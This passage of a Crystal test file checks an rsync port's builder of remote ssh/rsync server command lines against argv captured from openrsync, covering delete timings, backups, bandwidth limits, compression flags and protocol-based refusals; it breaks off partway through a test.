require "./spec_helper"
require "../src/openrsync_crystal_core/server_args"
require "file_utils"

# Every `expected` below is the verbatim argv that openrsync's
# `fargs_cmdline()` (`fargs.c`) returns for the same options, captured by
# compiling the unmodified upstream file against a small harness:
#
#   cc -I<upstream> -o /tmp/h2 /tmp/h2.c <upstream>/fargs.c /tmp/stubs.c
#
# where the stubs provide `verbose` and openrsync's `addargs`/`getarg` from
# `misc.c` (the rest of `misc.c` needs a full build). The harness fills in
# `struct opts` and `struct fargs` field by field and prints the result as a
# quoted list, so the strings did not come from this port. `mode`, `sources`,
# `sink` and `host` are the `struct fargs` fields; the remote-shell form is
# the only one covered, since the daemon (`socket.c`) is out of scope.
#
# Three deliberate divergences are layered over those captured strings: a
# `--` guard follows the ssh options so a hostile host can never be read as
# one, every word from the remote program onwards is shell quoted (ordinary
# words are byte-identical, a space or quote is wrapped), and an unqualified
# `--delete` is spelled `--delete-before` so the peer deletes with openrsync's
# timing. The `bit8` case also drops the `--dirs` that `fargs.c` emits for
# `-8`, which is an upstream bug: `-8` is `--8-bit-output` and `--dirs` is
# `-d`.
#
# Each command line is also replayed against the stock `rsync` on the machine:
# it parses the argv itself and anything it calls an unknown option or a
# syntax error fails the test.
class ServerArgsTest < Minitest::Test
  alias Options = OpenRsyncCrystalCore::Options
  alias ServerArgs = OpenRsyncCrystalCore::ServerArgs
  alias FilesFrom = OpenRsyncCrystalCore::FilesFrom

  # One captured command line: the options that fed `fargs_cmdline()`, the
  # `struct fargs` fields around them and the argv it produced.
  private record CommandCase,
    name : String,
    expected : Array(String),
    mode : Symbol = :sender,
    options : Options = Options.new,
    sources : Array(String) = [] of String,
    sink : String? = nil,
    host : String? = "example.com",
    verbose : Int32 = 0

  REMOTE = "example.com"

  CASES = [
    # A push: we are the sender, so the remote end gets no --sender and only
    # our sink is named.
    CommandCase.new(name: "push_recursive", options: Options.new(recursive: true),
      sink: "/var/www", expected: %w[ssh -- example.com rsync --server -r . /var/www]),

    # A pull: the remote end is the sender, so it gets --sender and the
    # source paths; our local sink (dst) stays home.
    CommandCase.new(name: "pull_recursive", mode: :receiver, options: Options.new(recursive: true),
      sources: ["src/"], sink: "dst",
      expected: %w[ssh -- example.com rsync --server --sender -r . src/]),

    # -p -t -g -o -l -D -r on a push.
    CommandCase.new(name: "preserve_push",
      options: Options.new(recursive: true, preserve_perms: true, preserve_times: true,
        preserve_gids: true, preserve_uids: true, preserve_links: true,
        devices: true, specials: true),
      sink: "/var/www",
      expected: %w[ssh -- example.com rsync --server -g -l -o -p -D -r -t . /var/www]),

    # The same flags on a pull.
    CommandCase.new(name: "preserve_pull", mode: :receiver,
      options: Options.new(recursive: true, preserve_perms: true, preserve_times: true,
        preserve_gids: true, preserve_uids: true, preserve_links: true,
        devices: true, specials: true),
      sources: ["src/"], sink: "dst",
      expected: %w[ssh -- example.com rsync --server --sender -g -l -o -p -D -r -t . src/]),

    # --devices without --specials is sent as -D --no-specials.
    CommandCase.new(name: "devices_no_specials", options: Options.new(recursive: true, devices: true),
      sink: "/var/www",
      expected: %w[ssh -- example.com rsync --server -D -r --no-specials . /var/www]),

    # --specials without --devices.
    CommandCase.new(name: "specials_only", options: Options.new(recursive: true, specials: true),
      sink: "/var/www",
      expected: %w[ssh -- example.com rsync --server -r --specials . /var/www]),

    # --delete.
    CommandCase.new(name: "delete_push",
      options: Options.new(recursive: true, del: OpenRsyncCrystalCore::DeleteMode::Unspecified),
      sink: "/var/www",
      expected: %w[ssh -- example.com rsync --server --delete-before -r . /var/www]),

    # A delete timing is the receiving side's to act on, so a pull's sending
    # peer is sent no timing word (issue 112).
    CommandCase.new(name: "delete_during_pull", mode: :receiver,
      options: Options.new(recursive: true, del: OpenRsyncCrystalCore::DeleteMode::During),
      sources: ["src"], sink: "dst",
      expected: %w[ssh -- example.com rsync --server --sender -r . src]),

    # Each --delete timing.
    CommandCase.new(name: "delete_after",
      options: Options.new(recursive: true, del: OpenRsyncCrystalCore::DeleteMode::After),
      expected: %w[ssh -- example.com rsync --server --delete-after -r .]),
    CommandCase.new(name: "delete_before",
      options: Options.new(recursive: true, del: OpenRsyncCrystalCore::DeleteMode::Before),
      expected: %w[ssh -- example.com rsync --server --delete-before -r .]),
    CommandCase.new(name: "delete_delay",
      options: Options.new(recursive: true, del: OpenRsyncCrystalCore::DeleteMode::Delay),
      expected: %w[ssh -- example.com rsync --server --delete-delay -r .]),
    CommandCase.new(name: "delete_during",
      options: Options.new(recursive: true, del: OpenRsyncCrystalCore::DeleteMode::During),
      expected: %w[ssh -- example.com rsync --server --delete-during -r .]),
    CommandCase.new(name: "delete_excluded",
      options: Options.new(recursive: true, del: OpenRsyncCrystalCore::DeleteMode::Unspecified, del_excl: true),
      expected: %w[ssh -- example.com rsync --server --delete-before --delete-excluded -r .]),

    # A path argument with a space stays one remote word because it is
    # single-quoted for the remote login shell: on the sender it is the sink,
    # on the receiver each source.
    CommandCase.new(name: "space_sink_push", options: Options.new(recursive: true),
      sink: "my dir/dest dir",
      expected: ["ssh", "--", REMOTE, "rsync", "--server", "-r", ".", "'my dir/dest dir'"]),
    CommandCase.new(name: "space_source_pull", mode: :receiver, options: Options.new(recursive: true),
      sources: ["my dir/file name.txt"], sink: "dst",
      expected: ["ssh", "--", REMOTE, "rsync", "--server", "--sender", "-r", ".", "'my dir/file name.txt'"]),

    # Several pull sources, in the order given.
    CommandCase.new(name: "multi_source_pull", mode: :receiver, options: Options.new(recursive: true),
      sources: %w[one two three], sink: "dst",
      expected: %w[ssh -- example.com rsync --server --sender -r . one two three]),

    # An empty path becomes "." on either side.
    CommandCase.new(name: "empty_source_pull", mode: :receiver, sources: [""], sink: "dst",
      expected: %w[ssh -- example.com rsync --server --sender . .]),
    CommandCase.new(name: "empty_sink_push", sink: "",
      expected: %w[ssh -- example.com rsync --server . .]),

    # No sink at all: the terminator is the last element.
    CommandCase.new(name: "no_sink_push", expected: %w[ssh -- example.com rsync --server .]),

    # No host: a local server, so no ssh command and no host name.
    CommandCase.new(name: "local_push", options: Options.new(recursive: true), host: nil,
      sink: "/var/www", expected: %w[rsync --server -r . /var/www]),

    # -e "foo bar baz" is spliced into argv elements.
    CommandCase.new(name: "ssh_prog_push", options: Options.new(recursive: true,
      ssh_prog: "ssh -p 2222 -i /home/u/.ssh/id_ed25519"), sink: "/var/www",
      expected: %w[ssh -p 2222 -i /home/u/.ssh/id_ed25519 -- example.com rsync --server -r . /var/www]),
    CommandCase.new(name: "ssh_prog_tab", options: Options.new(ssh_prog: "ssh\t-o StrictHostKeyChecking=no"),
      expected: %w[ssh -o StrictHostKeyChecking=no -- example.com rsync --server .]),

    # -4/-6 go to ssh only when the program really is ssh.
    CommandCase.new(name: "ssh_prog_absolute_ipf4", options: Options.new(ssh_prog: "/usr/local/bin/ssh", ipf: 4),
      expected: %w[/usr/local/bin/ssh -4 -- example.com rsync --server .]),
    CommandCase.new(name: "ipf6_default_ssh", options: Options.new(ipf: 6),
      expected: %w[ssh -6 -- example.com rsync --server .]),
    CommandCase.new(name: "ipf4_not_ssh", options: Options.new(ssh_prog: "mosh", ipf: 4),
      expected: %w[mosh example.com rsync --server .]),

    # --rsync-path replaces the remote program, remote or local.
    CommandCase.new(name: "rsync_path_push", options: Options.new(rsync_path: "/usr/local/bin/rsync"),
      sink: "/var/www",
      expected: %w[ssh -- example.com /usr/local/bin/rsync --server . /var/www]),
    CommandCase.new(name: "rsync_path_local", options: Options.new(rsync_path: "/usr/local/bin/rsync"),
      host: nil, expected: %w[/usr/local/bin/rsync --server .]),

    # One -v per level, and -q when quiet.
    CommandCase.new(name: "verbose1", verbose: 1, expected: %w[ssh -- example.com rsync --server -v .]),
    CommandCase.new(name: "verbose2", verbose: 2, expected: %w[ssh -- example.com rsync --server -v -v .]),
    CommandCase.new(name: "verbose4", verbose: 4,
      expected: %w[ssh -- example.com rsync --server -v -v -v -v .]),
    CommandCase.new(name: "verbose_quiet", verbose: -1, expected: %w[ssh -- example.com rsync --server -q .]),

    CommandCase.new(name: "checksum", options: Options.new(checksum: true),
      expected: %w[ssh -- example.com rsync --server -c .]),
    CommandCase.new(name: "numeric_ids_full",
      options: Options.new(numeric_ids: OpenRsyncCrystalCore::NumericIds::Full),
      expected: %w[ssh -- example.com rsync --server --numeric-ids .]),
    CommandCase.new(name: "numeric_ids_stealth",
      options: Options.new(numeric_ids: OpenRsyncCrystalCore::NumericIds::Stealth),
      expected: %w[ssh -- example.com rsync --server .]),
    CommandCase.new(name: "dry_run_full",
      options: Options.new(dry_run: OpenRsyncCrystalCore::DryRun::Full),
      expected: %w[ssh -- example.com rsync --server -n .]),
    CommandCase.new(name: "dry_run_transfer_only",
      options: Options.new(dry_run: OpenRsyncCrystalCore::DryRun::TransferOnly),
      expected: %w[ssh -- example.com rsync --server .]),

    # --partial is a sender-only flag.
    CommandCase.new(name: "partial_sender", options: Options.new(partial: true),
      expected: %w[ssh -- example.com rsync --server --partial .]),
    CommandCase.new(name: "partial_receiver", mode: :receiver, options: Options.new(partial: true),
      sources: ["src"], sink: "dst", expected: %w[ssh -- example.com rsync --server --sender . src]),

    CommandCase.new(name: "omit_dir_times", options: Options.new(omit_dir_times: true),
      expected: %w[ssh -- example.com rsync --server -O .]),
    CommandCase.new(name: "sparse", options: Options.new(sparse: true),
      expected: %w[ssh -- example.com rsync --server -S .]),
    CommandCase.new(name: "hard_links", options: Options.new(hard_links: true),
      expected: %w[ssh -- example.com rsync --server -H .]),
    CommandCase.new(name: "update", options: Options.new(update: true),
      expected: %w[ssh -- example.com rsync --server -u .]),
    CommandCase.new(name: "whole_file", options: Options.new(whole_file: true),
      expected: %w[ssh -- example.com rsync --server -W .]),
    CommandCase.new(name: "ignore_existing", options: Options.new(ignore_existing: true),
      expected: %w[ssh -- example.com rsync --server --ignore-existing .]),
    CommandCase.new(name: "ignore_non_existing", options: Options.new(ignore_non_existing: true),
      expected: %w[ssh -- example.com rsync --server --ignore-non-existing .]),

    # -x twice for a doubled one-file-system.
    CommandCase.new(name: "one_file_system", options: Options.new(one_file_system: 1),
      expected: %w[ssh -- example.com rsync --server -x .]),
    CommandCase.new(name: "one_file_system_doubled", options: Options.new(one_file_system: 2),
      expected: %w[ssh -- example.com rsync --server -x -x .]),

    # Compression is refused until it is implemented: -z is never advertised,
    # so nothing here claims to the peer a token stream it will not get.
    CommandCase.new(name: "relative", options: Options.new(relative: true),
      expected: %w[ssh -- example.com rsync --server --relative .]),

    # -8 is --8-bit-output. openrsync additionally sends a stray --dirs for
    # it, an upstream bug this port does not copy.
    CommandCase.new(name: "bit8", options: Options.new(bit8: true),
      expected: %w[ssh -- example.com rsync --server -8 .]),
    CommandCase.new(name: "no_implied_dirs", options: Options.new(noimpdirs: true),
      expected: %w[ssh -- example.com rsync --server --no-implied-dirs .]),
    CommandCase.new(name: "copy_unsafe_links", options: Options.new(copy_unsafe_links: true),
      expected: %w[ssh -- example.com rsync --server --copy-unsafe-links .]),
    CommandCase.new(name: "safe_links", options: Options.new(safe_links: true),
      expected: %w[ssh -- example.com rsync --server --safe-links .]),

    # --ignore-times is a sender-only flag.
    CommandCase.new(name: "ignore_times_sender", options: Options.new(ignore_times: true),
      expected: %w[ssh -- example.com rsync --server --ignore-times .]),
    CommandCase.new(name: "ignore_times_receiver", mode: :receiver, options: Options.new(ignore_times: true),
      sources: ["src"], sink: "dst", expected: %w[ssh -- example.com rsync --server --sender . src]),

    # --out-format only reaches the remote end when we are a quiet sender, and
    # then only in the reduced form rsync writes: `%i` when the caller wants
    # itemized output (measured: `--out-format=%i%n` asks the peer for
    # `--log-format=%i`), `X` when it wants neither `%i` nor `%o`.
    CommandCase.new(name: "out_format_sender", options: Options.new(out_format: "%i %n"),
      expected: %w[ssh -- example.com rsync --server --log-format=%i .]),
    CommandCase.new(name: "out_format_without_itemize", options: Options.new(out_format: "%n"),
      expected: %w[ssh -- example.com rsync --server --log-format=X .]),
    # A verbose run still tells the peer it wants itemized output — only the
    # bare `X` form is dropped, because a verbose run has rsync pick a format of
    # its own.
    CommandCase.new(name: "out_format_verbose", options: Options.new(out_format: "%i %n"), verbose: 1,
      expected: %w[ssh -- example.com rsync --server -v --log-format=%i .]),
    CommandCase.new(name: "out_format_verbose_without_itemize", options: Options.new(out_format: "%n"), verbose: 1,
      expected: %w[ssh -- example.com rsync --server -v .]),
    CommandCase.new(name: "out_format_receiver", mode: :receiver, options: Options.new(out_format: "%i %n"),
      sources: ["src"], sink: "dst", expected: %w[ssh -- example.com rsync --server --sender . src]),

    CommandCase.new(name: "force_delete", options: Options.new(force_delete: true),
      expected: %w[ssh -- example.com rsync --server --force .]),
    CommandCase.new(name: "ignore_errors", options: Options.new(ignore_errors: true),
      expected: %w[ssh -- example.com rsync --server --ignore-errors .]),

    # -J and --size-only are sender-only.
    CommandCase.new(name: "omit_link_times_sender", options: Options.new(omit_link_times: true),
      expected: %w[ssh -- example.com rsync --server -J .]),
    CommandCase.new(name: "omit_link_times_receiver", mode: :receiver, options: Options.new(omit_link_times: true),
      sources: ["src"], sink: "dst", expected: %w[ssh -- example.com rsync --server --sender . src]),
    CommandCase.new(name: "size_only", options: Options.new(size_only: true),
      expected: %w[ssh -- example.com rsync --server --size-only .]),

    # -K is sender-only; -L and -k are receiver-only.
    CommandCase.new(name: "keep_dirlinks_sender", options: Options.new(keep_dirlinks: true),
      expected: %w[ssh -- example.com rsync --server -K .]),
    CommandCase.new(name: "keep_dirlinks_receiver", mode: :receiver, options: Options.new(keep_dirlinks: true),
      sources: ["src"], sink: "dst", expected: %w[ssh -- example.com rsync --server --sender . src]),
    CommandCase.new(name: "copy_links_sender", options: Options.new(copy_links: true),
      expected: %w[ssh -- example.com rsync --server .]),
    CommandCase.new(name: "copy_links_receiver", mode: :receiver, options: Options.new(copy_links: true),
      sources: ["src"], sink: "dst", expected: %w[ssh -- example.com rsync --server --sender -L . src]),
    CommandCase.new(name: "copy_dirlinks_receiver", mode: :receiver, options: Options.new(copy_dirlinks: true),
      sources: ["src"], sink: "dst", expected: %w[ssh -- example.com rsync --server --sender -k . src]),

    # --max-delete, including the -1 that means "no limit but still ask".
    CommandCase.new(name: "max_delete", options: Options.new(max_delete: 5),
      expected: %w[ssh -- example.com rsync --server --max-delete=5 .]),
    # 0 is "delete nothing", which stock spells -1 to its peer (measured).
    CommandCase.new(name: "max_delete_zero", options: Options.new(max_delete: 0_i64),
      expected: %w[ssh -- example.com rsync --server --max-delete=-1 .]),
    CommandCase.new(name: "max_delete_negative", options: Options.new(max_delete: -1),
      expected: %w[ssh -- example.com rsync --server --max-delete=-1 .]),

    # Backups: the default suffix "~" is implied unless it was named.
    CommandCase.new(name: "backup", options: Options.new(backup: true),
      expected: %w[ssh -- example.com rsync --server --backup .]),
    CommandCase.new(name: "backup_dir", options: Options.new(backup_dir: "/tmp/bak"),
      expected: %w[ssh -- example.com rsync --server --backup-dir /tmp/bak .]),
    CommandCase.new(name: "backup_suffix", options: Options.new(backup_suffix: ".old"),
      expected: %w[ssh -- example.com rsync --server --suffix .old .]),
    CommandCase.new(name: "backup_suffix_default", options: Options.new(backup_suffix: "~"),
      expected: %w[ssh -- example.com rsync --server .]),
    CommandCase.new(name: "backup_suffix_default_given",
      options: Options.new(backup_suffix: "~", backup_suffix_given: true),
      expected: %w[ssh -- example.com rsync --server --suffix '~' .]),
    CommandCase.new(name: "backup_suffix_empty_with_dir",
      options: Options.new(backup_dir: "/tmp/bak", backup_suffix: ""),
      expected: %w[ssh -- example.com rsync --server --backup-dir /tmp/bak .]),

    # Size bounds are only sent when set; 0 is a real value.
    CommandCase.new(name: "max_size", options: Options.new(max_size: 1024),
      expected: %w[ssh -- example.com rsync --server --max-size=1024 .]),
    CommandCase.new(name: "min_size_zero", options: Options.new(min_size: 0),
      expected: %w[ssh -- example.com rsync --server --min-size=0 .]),
    CommandCase.new(name: "sizes_unset", options: Options.new(max_size: -1, min_size: -1),
      expected: %w[ssh -- example.com rsync --server .]),

    # --bwlimit is converted to KiB/s, rounded to the nearest with half up as
    # stock measures it (512 B/s is 1, 1536 B/s is 2, 1 MB/s is 977), and a
    # limit that is set never reaches the peer as 0, which means no limit.
    CommandCase.new(name: "bwlimit_half_kib", options: Options.new(bwlimit: 512),
      expected: %w[ssh -- example.com rsync --server --bwlimit=1 .]),
    CommandCase.new(name: "bwlimit_below_1k", options: Options.new(bwlimit: 1023),
      expected: %w[ssh -- example.com rsync --server --bwlimit=1 .]),
    CommandCase.new(name: "bwlimit_1024", options: Options.new(bwlimit: 1024),
      expected: %w[ssh -- example.com rsync --server --bwlimit=1 .]),
    CommandCase.new(name: "bwlimit_1536_rounds_up", options: Options.new(bwlimit: 1536),
      expected: %w[ssh -- example.com rsync --server --bwlimit=2 .]),
    CommandCase.new(name: "bwlimit_1535_rounds_down", options: Options.new(bwlimit: 1535),
      expected: %w[ssh -- example.com rsync --server --bwlimit=1 .]),
    CommandCase.new(name: "bwlimit_nearest", options: Options.new(bwlimit: 500_000),
      expected: %w[ssh -- example.com rsync --server --bwlimit=488 .]),
    CommandCase.new(name: "bwlimit_1mb", options: Options.new(bwlimit: 1_000_000),
      expected: %w[ssh -- example.com rsync --server --bwlimit=977 .]),

    CommandCase.new(name: "block_size", options: Options.new(block_size: 1024),
      expected: %w[ssh -- example.com rsync --server -B1024 .]),

    # -T is sender-only.
    CommandCase.new(name: "temp_dir_sender", options: Options.new(temp_dir: "/var/tmp"),
      expected: %w[ssh -- example.com rsync --server --temp-dir /var/tmp .]),
    CommandCase.new(name: "temp_dir_receiver", mode: :receiver, options: Options.new(temp_dir: "/var/tmp"),
      sources: ["src"], sink: "dst", expected: %w[ssh -- example.com rsync --server --sender . src]),

    # --xxx-dest, one flag per directory, sender-only.
    CommandCase.new(name: "compare_dest_sender",
      options: Options.new(alt_base_mode: OpenRsyncCrystalCore::BaseMode::Compare, basedir: %w[/old /older]),
      expected: %w[ssh -- example.com rsync --server --compare-dest=/old --compare-dest=/older .]),
    CommandCase.new(name: "copy_dest_sender",
      options: Options.new(alt_base_mode: OpenRsyncCrystalCore::BaseMode::Copy, basedir: ["/old"]),
      expected: %w[ssh -- example.com rsync --server --copy-dest=/old .]),
    CommandCase.new(name: "link_dest_sender",
      options: Options.new(alt_base_mode: OpenRsyncCrystalCore::BaseMode::Link, basedir: ["/old"]),
      expected: %w[ssh -- example.com rsync --server --link-dest=/old .]),
    CommandCase.new(name: "link_dest_receiver", mode: :receiver,
      options: Options.new(alt_base_mode: OpenRsyncCrystalCore::BaseMode::Link, basedir: ["/old"]),
      sources: ["src"], sink: "dst", expected: %w[ssh -- example.com rsync --server --sender . src]),
    CommandCase.new(name: "link_dest_without_basedir",
      options: Options.new(alt_base_mode: OpenRsyncCrystalCore::BaseMode::Link),
      expected: %w[ssh -- example.com rsync --server .]),

    # Everything on at once, to pin the order of the whole command line.
    CommandCase.new(name: "kitchen_sink_push",
      options: Options.new(recursive: true, preserve_perms: true, preserve_times: true,
        preserve_gids: true, preserve_uids: true, preserve_links: true, devices: true,
        specials: true, checksum: true, update: true,
        numeric_ids: OpenRsyncCrystalCore::NumericIds::Full,
        del: OpenRsyncCrystalCore::DeleteMode::Unspecified, max_delete: 10),
      sink: "/srv/site",
      expected: %w[ssh -- example.com rsync --server --delete-before -c --numeric-ids -g -l -o -p -D -r -t -u
        --max-delete=10 . /srv/site]),
  ]

  def test_goldens_from_openrsync
    CASES.each do |entry|
      actual = ServerArgs.build(entry.options, entry.mode,
        sources: entry.sources, sink: entry.sink, host: entry.host, verbose: entry.verbose)
      assert_equal entry.expected, actual, "command line for #{entry.name}"
    end
  end

  # The receiver-only options belong to the side that holds the destination,
  # so stock keeps them off a pull's sending server and sends them to a push's
  # receiver (issues 112 and 95).
  def test_receiver_only_options_are_not_forwarded_to_a_pull_sender
    options = Options.new(recursive: true,
      del: OpenRsyncCrystalCore::DeleteMode::During, del_excl: true,
      max_delete: 5_i64, ignore_existing: true, ignore_non_existing: true,
      omit_dir_times: true, max_size: 1024_i64, min_size: 16_i64)

    push = ServerArgs.build(options, :sender, sink: "dst", host: REMOTE)
    pull = ServerArgs.build(options, :receiver, sources: ["src/"], host: REMOTE)

    %w[--delete-during --delete-excluded --max-delete=5 --ignore-existing
      --ignore-non-existing -O --max-size=1024 --min-size=16].each do |word|
      assert_includes push, word, "push argv should carry #{word}"
      refute_includes pull, word, "pull argv should not carry #{word}"
    end
  end

  # A bare delete's settled timing is also a receiver-only word: a pull keeps
  # the timing to itself and neither collapses it nor sends it to the sender.
  def test_a_pull_keeps_its_delete_timing_home
    options = Options.new(recursive: true,
      del: OpenRsyncCrystalCore::DeleteMode::Unspecified)

    pull = ServerArgs.build(options, :receiver, sources: ["src/"],
      host: REMOTE, protocol: 31)
    refute pull.any?(&.starts_with?("--delete")),
      "a pull's sending server has no delete timing to act on"
  end

  # An empty backup suffix is meaningless beside the original name: stock
  # refuses it unless a backup directory was named, and so does the builder
  # (issue 117).
  def test_an_empty_backup_suffix_without_a_backup_dir_is_refused
    error = assert_raises(OpenRsyncCrystalCore::Error) do
      ServerArgs.build(Options.new(backup: true, backup_suffix: ""),
        :sender, host: REMOTE)
    end
    assert_includes error.message.to_s, "--suffix cannot be empty without a --backup-dir"

    allowed = ServerArgs.build(
      Options.new(backup: true, backup_suffix: "", backup_dir: "/tmp/bak"),
      :sender, host: REMOTE)
    assert_includes allowed, "--backup-dir"
    refute_includes allowed, "--suffix"
  end

  # A block size is bounded by the protocol's ceiling: 128 KiB from protocol 30
  # and 512 MiB below it (issue 113).
  def test_a_block_size_past_the_protocol_ceiling_is_refused
    error = assert_raises(OpenRsyncCrystalCore::Error) do
      ServerArgs.build(Options.new(recursive: true, block_size: 131_073_i64),
        :sender, host: REMOTE, protocol: 30)
    end
    assert_includes error.message.to_s, "too large"
    assert_includes error.message.to_s, "128.00K"

    error = assert_raises(OpenRsyncCrystalCore::Error) do
      ServerArgs.build(Options.new(recursive: true, block_size: 536_870_913_i64),
        :sender, host: REMOTE, protocol: 27)
    end
    assert_includes error.message.to_s, "too large"
    assert_includes error.message.to_s, "512.00M"

    error = assert_raises(OpenRsyncCrystalCore::Error) do
      ServerArgs.build(Options.new(recursive: true, block_size: -1_i64),
        :sender, host: REMOTE, protocol: 31)
    end
    assert_includes error.message.to_s, "too large"

    at_ceiling = ServerArgs.build(
      Options.new(recursive: true, block_size: 131_072_i64), :sender,
      host: REMOTE, protocol: 30)
    assert_includes at_ceiling, "-B131072"
  end

  # Below protocol 30 compression is the command line's own: a bare `-z` is the
  # legacy `zlib` stream and goes out as the flag alone, with no `e` capability
  # string, because nothing is negotiated there.
  def test_compression_below_protocol_30_is_sent_without_a_capability_string
    argv = ServerArgs.build(Options.new(compress: true), :receiver, host: REMOTE,
      protocol: 29)

    assert_includes argv, "-z"
    refute argv.any?(&.starts_with?("-e"))

    named = ServerArgs.build(Options.new(compress_choice: OpenRsyncCrystalCore::Compression::Zlibx),
      :receiver, host: REMOTE, protocol: 27)
    assert_includes named, "--new-compress"
  end

  # The attribute block is written with the byte-reduced integers protocol 30
  # added, so `-X` below it would put a field on the peer's command line this
  # side could not spell. The capability string does not change: `-X` asks for
  # no feature the handshake negotiates.
  def test_extended_attributes_below_protocol_30_are_refused
    error = assert_raises(OpenRsyncCrystalCore::Error) do
      ServerArgs.build(Options.new(xattrs: true), :receiver, host: REMOTE,
        protocol: 29)
    end
    assert_match(/protocol 30 or higher/, error.message)

    argv = ServerArgs.build(Options.new(xattrs: true), :receiver, host: REMOTE,
      protocol: 31)
    assert_includes argv, "-X"
    plain = ServerArgs.build(Options.new, :receiver, host: REMOTE, protocol: 31)
    assert_equal plain.select(&.starts_with?("-e")), argv.select(&.starts_with?("-e")),
      "-X must not change the capability string"
  end

  # `-z` asks the peer to compress and leaves the method to the name lists,
  # while the capability string grows the `v` that opens those lists.
  def test_compression_asks_the_peer_with_z_and_the_v_capability
    argv = ServerArgs.build(Options.new(compress: true), :receiver, host: REMOTE,
      protocol: 30)

    assert_includes argv, "-z"
    assert_includes argv, "-e.#{OpenRsyncCrystalCore::CompatFlags::CAPABILITIES}v"
  end

  # A named method skips the name lists, so the command line has to say which
  # stream the peer should write: rsync's own spellings, one per method.
  def test_a_named_method_travels_on_the_command_line
    cases = {
      OpenRsyncCrystalCore::Compression::Zlibx => "--new-compress",
      OpenRsyncCrystalCore::Compression::Zlib  => "--old-compress",
      OpenRsyncCrystalCore::Compression::Lz4   => "--compress-choice=lz4",
      OpenRsyncCrystalCore::Compression::Zstd  => "--compress-choice=zstd",
    }

    cases.each do |method, flag|
      argv = ServerArgs.build(Options.new(compress: true, compress_choice: method),
        :receiver, host: REMOTE, protocol: 31)

      assert_includes argv, flag, "argv for #{method}"
      # The legacy method is also spelled with the switch that turns
      # compression on, the way rsync's server line carries both.
      if method.zlib?
        assert_includes argv, "-z", "argv for #{method}"
      else
        refute_includes argv, "-z", "argv for #{method}"
      end
    end
  end

  # An explicit `--compress-choice=none` is the absence of compression even
  # beside `-z` or a level: stock writes the choice and no `-z`, and a level
  # still travels beside it. The peer reads the same answer back, so neither
  # side compresses.
  def test_an_explicit_no_compression_choice_is_not_compression
    none = OpenRsyncCrystalCore::Compression::None
    refute Options.new(compress: true, compress_choice: none).compression?
    refute Options.new(compress_level: 5, compress_choice: none).compression?

    plain = Options.new(compress: true, compress_choice: none)
    argv = ServerArgs.build(plain, :sender, sink: "/var/www", host: REMOTE, protocol: 31)
    assert_includes argv, "--compress-choice=none"
    refute_includes argv, "-z"
    refute_includes argv, "--old-compress"
    assert_equal none, OpenRsyncCrystalCore::ServerArgv.parse(remote_argv(argv)).compression

    leveled = ServerArgs.build(Options.new(compress: true, compress_choice: none,
      compress_level: 7), :sender, sink: "/var/www", host: REMOTE, protocol: 31)
    assert_includes leveled, "--compress-choice=none"
    assert_includes leveled, "--compress-level=7"
    refute_includes leveled, "-z"
    invocation = OpenRsyncCrystalCore::ServerArgv.parse(remote_argv(leveled))
    assert_equal none, invocation.compression
    assert_equal 7, invocation.compression_level_request

    # Naming a digest leaves no list for the capability string to negotiate,
    # so an explicit no-compression choice sends no `v` either.
    named = ServerArgs.build(Options.new(compress: true, compress_choice: none,
      checksum_choice: OpenRsyncCrystalCore::Checksum::Algorithm::MD5),
      :sender, sink: "/var/www", host: REMOTE, protocol: 31)
    assert_includes named, "--compress-choice=none"
    refute named.any? { |word| word.starts_with?("-e") && word.includes?('v') }

    # A choice to leave the stream plain is not compression below protocol 30.
    older = ServerArgs.build(plain, :sender, sink: "/var/www", host: REMOTE, protocol: 29)
    assert_includes older, "--compress-choice=none"
    refute_includes older, "-z"
  end

  # A level is forwarded, and only once there is compression for it to level:
  # rsync sends the number after the switch that turns compression on.
  def test_a_compress_level_travels_with_compression
    argv = ServerArgs.build(Options.new(compress: true, compress_level: 7),
      :receiver, host: REMOTE, protocol: 31)

    assert_includes argv, "-z"
    assert_includes argv, "--compress-level=7"
  end

  # A level with no `-z` and no named method still asks for compression, which
  # is rsync's own reading of the option, so the level travels with it.
  def test_a_compress_level_alone_asks_for_compression
    argv = ServerArgs.build(Options.new(compress_level: 3), :receiver, host: REMOTE,
      protocol: 31)

    assert_includes argv, "-z"
    assert_includes argv, "--compress-level=3"
  end

  # The suffix list is the receiving client's to forward, because the side it
  # changes is the sending peer's. A push leaves it off.
  def test_skip_compress_only_reaches_a_sending_peer
    pull = ServerArgs.build(Options.new(compress: true, skip_compress: "gz/jpg"),
      :receiver, host: REMOTE, protocol: 31)
    push = ServerArgs.build(Options.new(compress: true, skip_compress: "gz/jpg"),
      :sender, sink: "/var/www", host: REMOTE, protocol: 31)

    assert_includes pull, "--skip-compress=gz/jpg"
    refute_includes push, "--skip-compress=gz/jpg"
  end

  # `-4` and `-6` are the only address families the remote command line can
  # spell, and the field is an `Int32` a caller fills in directly. Anything
  # else would reach the peer as a nonsense `-N`, so it is refused here.
  def test_an_address_family_other_than_4_or_6_is_refused
    [5, -4, 46].each do |ipf|
      error = assert_raises(OpenRsyncCrystalCore::Error) do
        ServerArgs.build(Options.new(ipf: ipf), :receiver, host: REMOTE)
      end

      assert_match(/ipf must be 0, 4 or 6, got #{ipf}/, error.message)
    end
  end

  # rsync parses this argv itself, so anything it calls an unknown option or
  # a syntax error means the command line is wrong. A complete run gets as
  # far as the protocol handshake and dies on the empty stdin instead.
  def test_stock_rsync_accepts_the_command_line
    CASES.each do |entry|
      argv = ServerArgs.build(entry.options, entry.mode,
        sources: entry.sources, sink: entry.sink, host: entry.host, verbose: entry.verbose)

      assert_rsync_parses(entry.name, argv)
    end
  end

  # --files-from has no openrsync counterpart, so there is no captured argv to
  # compare against: this is rsync's own contract, where a pull tells the
  # remote sender to read the names from the wire before building its list.
  # A push builds the list itself, so its command line is untouched.
  def test_files_from_only_reaches_the_remote_sender
    options = Options.new(recursive: true, files_from: true, relative: true)

    assert_equal %w[ssh -- example.com rsync --server --sender -r --relative --files-from=- --from0 . src/],
      ServerArgs.build(options, :receiver, sources: ["src/"], host: REMOTE)
    assert_equal %w[ssh -- example.com rsync --server -r --relative . /var/www],
      ServerArgs.build(options, :sender, sink: "/var/www", host: REMOTE)

    assert_rsync_parses("files_from_pull",
      ServerArgs.build(options, :receiver, sources: ["src/"], host: REMOTE))
  end

  # A list on the far end reaches the peer's command line in *either*
  # direction, because the peer is the side that opens it: for a pull the
  # remote sender builds the list from its own file, and for a push the remote
  # receiving server reads it and forwards the names back. Measured against
  # rsync 3.5.0 through a logging stand-in for ssh, which writes the path as a
  # word of its own (`--files-from /path`).
  def test_a_remote_list_is_named_on_the_peers_command_line
    # A list that really exists, because `assert_rsync_parses` runs the peer
    # and the peer is the side that opens the file.
